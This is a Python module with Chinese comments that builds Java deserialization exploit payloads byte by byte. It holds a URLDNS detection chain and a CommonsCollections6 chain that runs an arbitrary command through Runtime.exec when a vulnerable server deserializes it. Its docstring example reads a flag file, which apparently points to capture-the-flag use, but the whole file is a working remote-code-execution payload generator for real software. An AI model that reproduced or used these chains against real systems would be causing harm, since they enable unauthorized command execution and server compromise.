# -*- coding: utf-8 -*-
"""chains.py -- 内层 gadget 链（纯 Python 字节级构造，无 ysoserial）。

- urldns(host)   URLDNS 检测链：反序列化时触发一次 DNS 查询。
                 纯 JDK 类，目标不需要任何 gadget 库。
- cc6(cmd)       CommonsCollections6 RCE 链：HashSet 反序列化时
                 TiedMapEntry.hashCode() -> LazyMap.get() ->
                 ChainedTransformer -> InvokerTransformer -> exec。
                 目标 classpath 需要 commons-collections 3.2.1。

serialVersionUID 与字段布局由本地 JDK 生成的参考流逐项核对。
"""

from jser import (
    MAGIC,
    SC_SERIALIZABLE,
    SC_WRITE_METHOD,
    blockdata,
    classdesc,
    clazz,
    f32,
    i32,
    null,
    obj,
    obj_array,
    string,
)


# --------------------------------------------------------------------------- #
# URLDNS（检测）
# --------------------------------------------------------------------------- #
def urldns(host):
    url = obj(
        "java.net.URL",
        -7627629688361524110,
        SC_SERIALIZABLE | SC_WRITE_METHOD,
        [
            ("I", "hashCode", None),
            ("I", "port", None),
            ("L", "authority", "Ljava/lang/String;"),
            ("L", "file", "Ljava/lang/String;"),
            ("L", "host", "Ljava/lang/String;"),
            ("L", "protocol", "Ljava/lang/String;"),
            ("L", "ref", "Ljava/lang/String;"),
        ],
        [i32(-1), i32(-1), string(host), string("/"), string(host), string("http"), null()],
    )
    hashmap = obj(
        "java.util.HashMap",
        362498820763181265,
        SC_SERIALIZABLE | SC_WRITE_METHOD,
        [("F", "loadFactor", None), ("I", "threshold", None)],
        [f32(0.75), i32(12)],
        custom=blockdata(i32(16) + i32(1)) + url + string("x"),
    )
    return MAGIC + hashmap


# --------------------------------------------------------------------------- #
# CC6（RCE）
# --------------------------------------------------------------------------- #
def _runtime_class():
    return clazz("java.lang.Runtime", 0, 0, ())


def _string_class():
    return clazz("java.lang.String", -6849794470754667710, SC_SERIALIZABLE, ())


def _object_class():
    return clazz("java.lang.Object", 0, 0, ())


def _class_array_class():
    return clazz("[Ljava.lang.Class;", -6118465897992725863, SC_SERIALIZABLE, ())


def _string_array_class():
    return clazz("[Ljava.lang.String;", -5921575005990323385, SC_SERIALIZABLE, ())


def _object_array_class():
    return clazz("[Ljava.lang.Object;", -8012369246846506644, SC_SERIALIZABLE, ())


def _class_array(elems):
    return obj_array("[Ljava.lang.Class;", -6118465897992725863, elems)


def _object_array(elems):
    return obj_array("[Ljava.lang.Object;", -8012369246846506644, elems)


def _string_array(items):
    return obj_array("[Ljava.lang.String;", -5921575005990323385, [string(x) for x in items])


def _constant(value):
    return obj(
        "org.apache.commons.collections.functors.ConstantTransformer",
        6374440726369055124,
        SC_SERIALIZABLE,
        [("L", "iConstant", "Ljava/lang/Object;")],
        [value],
    )


def _invoker(method, param_types, args):
    return obj(
        "org.apache.commons.collections.functors.InvokerTransformer",
        -8653385846894047688,
        SC_SERIALIZABLE,
        [
            ("[", "iArgs", "[Ljava/lang/Object;"),
            ("L", "iMethodName", "Ljava/lang/String;"),
            ("[", "iParamTypes", "[Ljava/lang/Class;"),
        ],
        [args, string(method), param_types],
    )


def _integer(n):
    return obj(
        "java.lang.Integer",
        1360826667806852920,
        SC_SERIALIZABLE,
        [("I", "value", None)],
        [i32(n)],
        superdesc=classdesc("java.lang.Number", -8742448824652078965, SC_SERIALIZABLE, []),
    )


def _chained(transformers):
    arr = obj_array(
        "[Lorg.apache.commons.collections.Transformer;",
        -4803604734341277543,
        transformers,
    )
    return obj(
        "org.apache.commons.collections.functors.ChainedTransformer",
        3514945074733160196,
        SC_SERIALIZABLE,
        [("[", "iTransformers", "[Lorg/apache/commons/collections/Transformer;")],
        [arr],
    )


def _lazy_map(inner_map, factory):
    return obj(
        "org.apache.commons.collections.map.LazyMap",
        7990956402564206740,
        SC_SERIALIZABLE | SC_WRITE_METHOD,
        [("L", "factory", "Lorg/apache/commons/collections/Transformer;")],
        [factory],
        custom=inner_map,  # LazyMap.writeObject 手动写出被包装的 map
    )


def _hash_map_empty():
    return obj(
        "java.util.HashMap",
        362498820763181265,
        SC_SERIALIZABLE | SC_WRITE_METHOD,
        [("F", "loadFactor", None), ("I", "threshold", None)],
        [f32(0.75), i32(12)],
        custom=blockdata(i32(16) + i32(0)),
    )


def _tied_entry(key, map_obj):
    return obj(
        "org.apache.commons.collections.keyvalue.TiedMapEntry",
        -8453869361373831205,
        SC_SERIALIZABLE,
        [
            ("L", "key", "Ljava/lang/Object;"),
            ("L", "map", "Ljava/util/Map;"),
        ],
        [key, map_obj],
    )


def _hash_set(elem):
    return obj(
        "java.util.HashSet",
        -5024744406713321676,
        SC_SERIALIZABLE | SC_WRITE_METHOD,
        [],
        [],
        custom=blockdata(i32(2) + f32(0.75) + i32(1)) + elem,
    )


def cc6(cmd):
    """cmd: 命令参数列表，例如 ["/bin/sh", "-c", "cat /flag.txt"]"""
    transformers = [
        _constant(_runtime_class()),
        _invoker(
            "getMethod",
            _class_array([_string_class(), _class_array_class()]),
            _object_array([string("getRuntime"), _class_array([])]),
        ),
        _invoker(
            "invoke",
            _class_array([_object_class(), _object_array_class()]),
            _object_array([null(), _object_array([])]),
        ),
        _invoker(
            "exec",
            _class_array([_string_array_class()]),
            _object_array([_string_array(cmd)]),
        ),
        _constant(_integer(1)),
    ]
    chain = _chained(transformers)
    lazy = _lazy_map(_hash_map_empty(), chain)
    entry = _tied_entry(string("foo"), lazy)
    return MAGIC + _hash_set(entry)
